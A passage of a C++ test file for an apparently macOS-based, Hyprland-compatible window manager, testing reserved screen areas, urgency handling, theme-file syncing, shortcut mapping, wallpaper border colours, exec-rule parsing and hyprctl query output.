    r.open(1);
    CHECK(r.w(1).target == (Box{0, 40, 900, 760}));
    CHECK(ctl("reserve 0 46 0 0 " + me) == "ok");
    CHECK(r.w(1).target == (Box{0, 40, 900, 714})); // the config still counts
    CHECK(second() == (Box{1000, 0, 1000, 754}));
    r.wm.reloadConfig();
    CHECK(r.w(1).target.h == 714);
    CHECK(ctl("reserve 60 20 0 0") == "ok"); // the larger one wins
    CHECK(r.w(1).target == (Box{0, 60, 900, 694}));
    CHECK(ctl("reserve 0 0 0 0") == "ok" && r.w(1).target.h == 714);
    CHECK(ctl("reserve 0 0 0 0 " + me) == "ok" && r.w(1).target.h == 760);
    // one display and the sides
    CHECK(ctl("reserve 10 0 50 30 " + me + " DP-1") == "ok");
    CHECK(second() == (Box{1050, 10, 920, 790}) && r.w(1).target == (Box{0, 40, 900, 760}));
    CHECK(ctl("reserve 0 30 0 0 " + me) == "ok" && r.w(1).target.h == 730 && second() == (Box{1050, 10, 920, 760}));
    CHECK(ctl("reserve 0 0 0 0 " + me + " DP-1") == "ok" && second() == (Box{1000, 0, 1000, 770}));
    CHECK(ctl("reserve 10 0 50 30 " + me + " DP-1") == "ok");
    r.be.gone.extract(getpid()).mapped()(); // crashed
    CHECK(r.w(1).target.h == 760 && second() == (Box{1000, 0, 1000, 800}));
    CHECK(ctl("reserve 0 30 0 0 " + me) == "ok" && r.be.gone.contains(getpid()));
    for (const char* bad : {"reserve", "reserve 1", "reserve 1 2", "reserve 1 2 3", "reserve a 2 0 0", "reserve 0 2x 0 0", "reserve -1 0 0 0", "reserve 0 nan 0 0", "reserve 0 0 0 5000", "reserve 0 9 0 0 -4", "reserve 0 9 0 0 99999999", "reserve 0 9 0 0 DP-1"}) CHECK(ctl(bad) != "ok");
    CHECK(r.w(1).target.h == 730);
    CHECK(ctl("j/monitors").find("\"workArea\": [1000, 0, 1000, 800]") != std::string::npos); // without the bars
}

static void testAttention() {
    Rig r("", 1);
    auto urgent = [&](const char* what) { return handleHyprCtl(r.wm, what, {}).find("\"urgent\": true") != std::string::npos; };
    r.open(1); r.open(2); r.d("workspace", "2"); r.open(3);
    r.wm.wantsAttention(1003); // it has the focus already
    CHECK(!urgent("j/clients") && !urgent("j/workspaces"));
    r.wm.wantsAttention(1001);
    CHECK(r.w(1).urgent && !r.w(2).urgent && urgent("j/clients") && urgent("j/workspaces"));
    CHECK(std::ranges::count_if(r.events, [](auto& e) { return e.starts_with("urgent>>"); }) == 1);
    r.wm.wantsAttention(1001); // still bouncing
    CHECK(std::ranges::count_if(r.events, [](auto& e) { return e.starts_with("urgent>>"); }) == 1);
    r.wm.wantsAttention(99); // no windows
    CHECK(r.d("focusurgentorlast") == "ok" && r.f() == 1 && !r.w(1).urgent && !urgent("j/workspaces"));
    CHECK(r.d("focusurgentorlast") == "ok" && r.f() != 1); // none left so another one
    r.wm.wantsAttention(1002);
    r.d("workspace", "1");
    r.d("focuswindow", "address:0x2");
    CHECK(!r.w(2).urgent);
    // the window used last stands for its app
    auto x = mk(4, "app"); x.pid = 1002; r.wm.windowOpened(x);
    r.d("workspace", "2");
    r.wm.wantsAttention(1002);
    CHECK(r.w(4).urgent && !r.w(2).urgent);
}

static void testBarFacts() {
    Rig r("general:col.active_border = rgba(33ccffee) rgba(00ff99ee) 45deg\ngeneral:col.inactive_border = rgba(595959aa)\nbind = SUPER SHIFT, Return, togglegroup,\nbind = CTRL ALT, F, fullscreen, 0\n", 1);
    auto ctl = [&](const std::string& s) { return handleHyprCtl(r.wm, s, {}); };
    CHECK(ctl("j/colors").find("\"active\": {\"colors\": [\"#33ccffee\", \"#00ff99ee\"], \"angle\": 45}") != std::string::npos);
    CHECK(ctl("j/colors").find("\"inactive\": {\"colors\": [\"#595959aa\"]") != std::string::npos);
    r.open(1);
    const auto count = [&] { return std::ranges::count(r.events, std::string("bordercolors>>")); };
    const auto before = count();
    r.open(2);
    CHECK(count() == before);
    ctl("keyword general:col.active_border rgb(ff0000)");
    CHECK(count() == before + 1 && ctl("j/colors").find("#ff0000ff") != std::string::npos);
    CHECK(ctl("j/binds").find("\"macKeys\": \"⇧ ⌘ ↩\"") != std::string::npos && ctl("j/binds").find("\"macKeys\": \"⌃ ⌥ F\"") != std::string::npos);
    handleHyprCtl(r.wm, "keyword hyprcider:super_key option", {});
    CHECK(macShortcut(r.c, MOD_SUPER | MOD_SHIFT, "return") == "⌥ ⇧ ↩" && macShortcut(r.c, MOD_ALT, "f") == "⌘ F");
    handleHyprCtl(r.wm, "keyword hyprcider:super_key ctrl", {});
    CHECK(macShortcut(r.c, MOD_SUPER, "left") == "⌃ ←" && macShortcut(r.c, MOD_CTRL, "f") == "⌘ F");
}

static void testQuickzsh() {
    namespace fs = std::filesystem;
    const fs::path root = fs::temp_directory_path() / ("hm-quickzsh-" + std::to_string(getpid()));
    fs::remove_all(root);
    const fs::path ours = root / "ours", cfg = root / "config";
    auto put = [](const fs::path& p, const std::string& t) { fs::create_directories(p.parent_path()); std::ofstream(p) << t; };
    auto get = [](const fs::path& p) { std::ifstream f(p); return std::string(std::istreambuf_iterator<char>(f), {}); };
    put(ours / "hyprcider/index.ts", "one"); put(ours / "hyprcider/old.ts", "old"); put(ours / "imposter/index.tsx", "imposter"); put(ours / "imposter/LICENSE", "gpl");
    put(ours / "widgets/hyprcider.ts", "widget"); put(ours / "themes/imposter.tsx", "theme"); put(ours / "themes/waybar.tsx", "waybar");
    Quickzsh q(cfg.string(), ours.string());
    CHECK(q.available() && !q.setUp() && !q.connected() && !q.outdated() && !q.connect().empty() && !fs::exists(cfg));
    CHECK(!Quickzsh(cfg.string(), "").available());
    const std::string dock = "x\nexport const available = getWindowManager(\"ring\")?.isAvailable();\ny";
    put(cfg / "shell.tsx", "<Themes initial=\"home\" hotkey=\"alt+p\" />");
    put(cfg / "themes/workspace-dock.tsx", dock);
    put(cfg / "themes/home.tsx", "home");
    // someone elses file is safe
    put(cfg / "widgets/hyprcider.ts", "mine");
    CHECK(!q.connect().empty() && get(cfg / "widgets/hyprcider.ts") == "mine" && !fs::exists(cfg / "hyprcider"));
    fs::remove(cfg / "widgets/hyprcider.ts");
    put(cfg / "hyprcider/notes.txt", "mine");
    CHECK(!q.connect().empty() && get(cfg / "hyprcider/notes.txt") == "mine");
    fs::remove_all(cfg / "hyprcider");
    put(cfg / "imposter/notes.txt", "mine");
    CHECK(!q.connect().empty() && !fs::exists(cfg / "hyprcider") && q.disconnect().empty() && get(cfg / "imposter/notes.txt") == "mine");
    fs::remove_all(cfg / "imposter");

    CHECK(q.connect().empty() && q.connected() && !q.outdated());
    CHECK(get(cfg / "imposter/index.tsx") == "imposter" && get(cfg / "imposter/LICENSE") == "gpl");
    CHECK(get(cfg / "themes/imposter.tsx") == "theme" && get(cfg / "themes/workspace-dock.tsx").find("getWindowManager(\"hyprcider\")") != std::string::npos);
    // nor does an update touch someone elses folder
    fs::remove_all(cfg / "imposter"); put(cfg / "imposter/notes.txt", "mine");
    CHECK(q.outdated() && !q.update().empty() && get(cfg / "imposter/notes.txt") == "mine");
    fs::remove_all(cfg / "imposter");
    CHECK(q.update().empty() && !q.outdated());
    // an update leaves changed themes alone
    put(cfg / "themes/imposter.tsx", "changed");
    put(ours / "hyprcider/index.ts", "two"); fs::remove(ours / "hyprcider/old.ts");
    CHECK(q.outdated() && q.update().empty() && !q.outdated());
    CHECK(get(cfg / "hyprcider/index.ts") == "two" && !fs::exists(cfg / "hyprcider/old.ts") && get(cfg / "themes/imposter.tsx") == "changed");
    put(ours / "imposter/index.tsx", "newer");
    CHECK(q.outdated() && q.update().empty() && !q.outdated() && get(cfg / "imposter/index.tsx") == "newer");

    CHECK(q.disconnect().empty() && !q.connected() && !fs::exists(cfg / "hyprcider") && !fs::exists(cfg / "imposter") && !fs::exists(cfg / "themes/waybar.tsx"));
    CHECK(get(cfg / "themes/_imposter.tsx") == "changed" && get(cfg / "themes/workspace-dock.tsx") == dock && get(cfg / "themes/home.tsx") == "home");
    CHECK(q.update().empty() && !q.connected()); // only when connected
    CHECK(q.connect().empty() && get(cfg / "themes/imposter.tsx") == "changed" && !fs::exists(cfg / "themes/_imposter.tsx"));

    // the theme picker on a key thats taken
    const auto key = q.pickerHotkey();
    CHECK(key && key->alt && !key->cmd && key->key == "p" && key->text == "alt+p");
    Rig r("bind = SUPER, P, pseudo,\n");
    SystemFacts f; f.quickzsh = cfg.string();
    auto clashes = [&] { return std::ranges::count_if(problems(r.wm, f), [](auto& p) { return p.kind == Problem::Clash; }); };
    CHECK(clashes() == 0);
    handleHyprCtl(r.wm, "keyword hyprcider:super_key option", {});
    CHECK(clashes() == 1);
    put(cfg / "shell.tsx", "<Themes initial=\"home\" />");
    CHECK(clashes() == 0 && !q.pickerHotkey());

    HyprCtlExtras ex; ex.integrations = root.string(); ex.quickzshDir = cfg.string();
    fs::rename(ours, root / "quickzsh");
    CHECK(handleHyprCtl(r.wm, "quickzsh", ex) == "connected" && handleHyprCtl(r.wm, "quickzsh disconnect", ex) == "ok" && handleHyprCtl(r.wm, "quickzsh status", ex) == "not connected");
    CHECK(handleHyprCtl(r.wm, "quickzsh connect", ex) == "ok" && handleHyprCtl(r.wm, "quickzsh what", ex) != "ok");
    fs::remove_all(root);
}

static void testControlShortcuts() {
    using enum ControlKey;
    for (const char* k : {"c", "v", "x", "z", "a", "1", "comma", "minus"}) CHECK(controlShortcut(k, false, "com.apple.Safari") == Command);
    CHECK(controlShortcut("z", true, "com.apple.Safari") == Command); // redo keeps shift
    for (const char* k : {"tab", "space", "left", "return", "f3", "escape"}) CHECK(controlShortcut(k, false, "com.apple.Safari") == Leave);
    CHECK(controlShortcut("c", false, "com.apple.Terminal") == Leave);
    CHECK(controlShortcut("c", true, "com.apple.Terminal") == CommandWithoutShift);
    CHECK(controlShortcut("c", true, "org.gnu.Emacs") == Leave);
    CHECK(controlShortcut("c", false, "") == Command);
}

static void testWallpaperColors() {
    auto hueOf = [](uint32_t c) { // 0 red 1 green 2 blue is the strongest
        const uint32_t r = c >> 16 & 255, g = c >> 8 & 255, b = c & 255;
        return r >= g && r >= b ? 0 : g >= b ? 1 : 2;
    };
    std::vector<uint32_t> p(600, 0x102080);
    p.insert(p.end(), 200, 0x802010);
    p.insert(p.end(), 900, 0x000000); // black doesnt count
    const auto c = colorsFrom(p);
    CHECK(c.active.colors.size() == 2 && hueOf(c.active.colors[0]) == 2 && hueOf(c.active.colors[1]) == 0);
    CHECK((c.active.colors[0] & 255) >= 220 && c.active.colors[0] >> 24 == 0xee); // dark pictures still give a bright line
    CHECK(c.inactive.colors.size() == 1 && c.inactive.colors[0] >> 24 == 0xaa);
    const auto one = colorsFrom(std::vector<uint32_t>(100, 0x00ff00));
    CHECK(one.active.colors.size() == 2 && one.active.colors[0] != one.active.colors[1]);
    const auto gray = colorsFrom(std::vector<uint32_t>(100, 0x777777));
    CHECK(gray.active.colors == (std::vector<uint32_t>{0xeed8d8d8, 0xee9a9a9a}));

    Rig r("general:border_size = 2\ngeneral:col.active_border = rgb(ff0000)\nhyprcider:border_colors = wallpaper\n", 2);
    r.open(1);
    CHECK(r.be.borders[0].color.colors == std::vector<uint32_t>{0xffff0000}); // nothing read yet
    r.wm.wallpaperChanged(1, p);
    CHECK(r.be.borders[0].color == c.active); // borrowed from the other monitor
    r.wm.wallpaperChanged(0, std::vector<uint32_t>(100, 0x00ff00));
    CHECK(r.be.borders[0].color == one.active);
    r.c.keyword("hyprcider:border_colors", "config");
    r.wm.retileAll();
    CHECK(r.be.borders[0].color.colors == std::vector<uint32_t>{0xffff0000});
}

static void testExec() {
    CHECK(parseExec("[workspace 2 silent; float] kitty -e top").cmd == "kitty -e top");
    CHECK(parseExec("[workspace 2 silent; float] kitty").rules.size() == 2);
    CHECK(parseExec("[ -f /x ] && kitty").cmd == "[ -f /x ] && kitty");
    CHECK(withoutLauncher("uwsm app -- firefox --new") == "firefox --new");
    CHECK(withoutLauncher("uwsm app -s b -- firefox") == "firefox");
    CHECK(withoutLauncher("uwsm stop") == "uwsm stop");
    CHECK(withoutLauncher("kitty -- x") == "kitty -- x");
    CHECK(isMediaTool("wpctl set-volume X 5%+") && isMediaTool("uwsm app -- /usr/bin/playerctl next") && !isMediaTool("kitty"));

    Rig r("exec-once = [float; size 300 200] calc\nexec-once = [float] waybar\nworkspace = 5, on-created-empty:[float] pad\n"
          "bind = , XF86AudioMute, exec, wpctl set-mute X toggle\nbind = SUPER, XF86AudioMute, exec, wpctl set-mute Y toggle\nbind = , XF86AudioNext, exec, kitty\n");
    r.wm.startup();
    CHECK(r.be.execs.size() == 1 && r.be.execs[0] == "calc"); // still skipped
    r.open(1, "other");
    r.open(2, "calc");
    r.open(3, "calc"); // only the first window
    CHECK(!r.w(1).floating && r.w(2).floating && !r.w(3).floating);
    CHECK(r.w(2).floatBox.w == 300 && r.w(2).floatBox.h == 200);
    CHECK(r.d("exec", "[workspace 3 silent; no_anim on; tag +mine] term") == "ok");
    r.open(4, "term");
    CHECK(r.w(4).workspace == 3 && r.active() == 1 && r.w(4).noAnim && r.w(4).tags.contains("mine"));
    r.d("workspace", "5");
    r.open(5, "pad");
    CHECK(r.be.execs.back() == "pad" && r.w(5).workspace == 5 && r.w(5).floating);
    CHECK(r.d("execr", "[float] x") == "ok" && r.be.execs.back() == "[float] x");
    CHECK(r.wm.mediaKeyIsSystems(0, "xf86audiomute"));            // macos does this
    CHECK(!r.wm.mediaKeyIsSystems(MOD_SUPER, "xf86audiomute"));   // not with super
    CHECK(!r.wm.mediaKeyIsSystems(0, "xf86audionext"));           // bound to something else
    CHECK(r.wm.mediaKeyIsSystems(0, "xf86audioraisevolume"));     // not bound

    Rig l("hl.on('hyprland.start', function() hl.exec_cmd('calc', { float = true, workspace = '2 silent' }) hl.exec_cmd('waybar') end)\n"
          "hl.bind('XF86AudioMute', hl.dsp.exec_cmd('wpctl set-mute X toggle'))\nhl.bind('SUPER + T', hl.dsp.exec_cmd('term', { float = true }))\n", 1, "hyprland.lua");
    CHECK(l.c.errors().empty());
    l.wm.startup();
    CHECK(l.be.execs.size() == 1 && l.be.execs[0] == "calc");
    l.open(1, "calc");
    CHECK(l.w(1).floating && l.w(1).workspace == 2);
    CHECK(l.wm.handleKey(MOD_SUPER, "t", true, false) && l.be.execs.back() == "term");
    l.open(2, "term");
    CHECK(l.w(2).floating && l.wm.mediaKeyIsSystems(0, "xf86audiomute"));
}

static void testHyprctl() {
    Rig r("workspace = 7, persistent:true, monitor:eDP-1, gapsin:3, on-created-empty:pad\nbindled = SUPER, code:24, Close it, killactive\n"
          "windowrule = match:class calc, opacity 0.9 0.5, no_blur on, rounding 4\ngeneral:col.active_border = rgba(33ccffee) rgba(00ff99ee) 45deg\n", 2);
    auto q = [&](const std::string& c) { return handleHyprCtl(r.wm, c, {}); };
    auto has = [&](const std::string& c, const std::string& what) { const auto a = q(c); if (a.find(what) != std::string::npos) return true; std::printf("%s said: %s\n", c.c_str(), a.c_str()); return false; };
    r.open(1, "calc");
    r.open(2, "pad", "A \"b\"");
    r.d("tagwindow", "+work");
    CHECK(has("j/clients", "\"focusHistoryID\": 1") && has("j/clients", "\"tags\": [\"work\"]") && has("j/activewindow", "\"title\": \"A \\\"b\\\"\""));
    CHECK(has("clients", "\tfocusHistoryID: 0\n") && has("clients", "Window 1 -> t:\n\tmapped: 1\n"));
    CHECK(has("j/workspaces", "\"ispersistent\": true") && has("j/workspaces", "\"tiledLayout\": \"dwindle\"") && has("activeworkspace", "\twindows: 2\n"));
    CHECK(has("j/workspacerules", "\"gapsIn\": [3, 3, 3, 3]") && has("j/workspacerules", "\"workspaceString\": \"7\"") && has("workspacerules", "Workspace rule 7:\n\tmonitor: eDP-1\n"));
    CHECK(has("j/binds", "\"keycode\": 24") && has("j/binds", "\"description\": \"Close it\"") && has("binds", "bindled\n\tmodmask: 64\n"));
    CHECK(has("monitors", "Monitor DP-1 (ID 1):\n\t1000x800@60.00000 at 1000x0\n") && has("j/monitors", "\"focused\": true"));
    CHECK(q("getprop class:calc opacity_inactive") == "0.5" && q("j/getprop class:calc no_blur") == "{\"no_blur\": true}" && q("getprop class:calc rounding") == "4");
    CHECK(q("getprop class:pad active_border_color") == "ee33ccff ee00ff99 45deg" && q("getprop class:pad no_blur") == "false" && q("getprop class:pad nonsense") == "prop not found");
    CHECK(q("getprop class:none opacity") == "window not found" && q("j/getprop class:pad max_size") == "{\"max_size\": [null,null]}");
    CHECK(q("setprop class:pad border_size 6") == "ok" && q("getprop class:pad border_size") == "6" && has("j/decorations class:pad", "\"Border\""));
    CHECK(q("getoption general:col.active_border") == "custom type: ee33ccff ee00ff99 45deg\nset: true" && has("j/descriptions", "\"value\": \"general:border_size\""));
    CHECK(q("submap") == "default\n" && q("status") == "configProvider: hyprlang\nbackend: macos\n" && q("locked") == "false" && q("eval 1").starts_with("eval is only"));
    CHECK(has("j/layers", "{\"eDP-1\": {\"levels\"") && has("j/devices", "\"main\": true") && has("systeminfo", "Panel DP-1") && q("switchxkblayout all next") == "no device");
    CHECK(r.d("togglegroup") == "ok" && r.saw("togglegroup>>1,2"));
    r.d("focuswindow", "class:calc");
    CHECK(r.d("moveintogroup", "r") == "ok" && r.saw("moveintogroup>>1"));
    CHECK(r.d("togglegroup") == "ok" && (r.saw("togglegroup>>0,2,1") || r.saw("togglegroup>>0,1,2")));
    r.wm.layoutSwitched("French");
    CHECK(r.saw("activelayout>>macos-keyboard,French"));
    CHECK(q("kill") == "ok");
    const auto& f = r.w(1).frame;
    CHECK(r.wm.handleButton(0, 272, true, r.w(1).target.cx(), r.w(1).target.cy()) && r.be.signals.size() == 1 && r.be.signals[0].first >= 1001 && f.w > 0);
    r.wm.handleButton(0, 272, false, 0, 0);
    CHECK(!r.wm.handleButton(0, 272, true, 10, 10) && r.be.signals.size() == 1); // just one

    Rig l("hl.config({ general = { gaps_in = 5 } })", 1, "hyprland.lua");
    auto ql = [&](const std::string& c) { return handleHyprCtl(l.wm, c, {}); };
    CHECK(ql("version").starts_with("Hyprland 0.57.2 ") && ql("repl 1 + 2") == "3" && ql("eval x = 4") == "ok" && ql("repl x") == "4");
    CHECK(ql("j/getoption general:gaps_in") == "{\"option\": \"general:gaps_in\", \"css\": \"5 5 5 5\", \"set\": true}");
}

int main(int argc, char** argv) {
    testHyprctl();
    testExec();
    testScrolling();
    testStrip();
    testLimits();
    testGlide();
    testLoop();
    testMonocle();
    testLayoutMessages();
    testRules();
    testSelectors();
    testMovingAround();
    testCycling();
    testBindFlags();
    testFrameStats();
    testDwindle();
    testMaster();
    testMinimumSizes();
    testMouse("../examples/hyprland.conf");
    testMouse("../examples/hyprland.lua");
    testMouseMaster();
    testFollowMouse();
    testResizeKeepsWorking();
    testNoHoles();
    testReloadAndRetile();
    testPause();
    testDropPreview();
    testSession();
    testSessionDesktops();
    testGestures();
    testAppRules();
    testPresetsAndImport();
    testSearchAndPlan();
    testDiagnostics();
    testDesktops();
    testDesktopsInAdvance();
    testStacks();
    testDefaultConfig();
    testSettings();
    testWorkspaceAnimation();
    if (argc > 1) testIPC(argv[1]); // path to hyprctl
    if (argc > 1) testLuaApi();
    testChangesWhileRunning();
    testReserve();
    testAttention();
    testBarFacts();
    testQuickzsh();
    testControlShortcuts();
    testOldName();
    testSetups();
    testWallpaperColors();
    testBorders();
    testLua(argv[1]);
    testBezier();
    testConfig();
    std::printf("%d passed, %d failed\n", g_pass, g_fail);
    return g_fail ? 1 : 0;
}
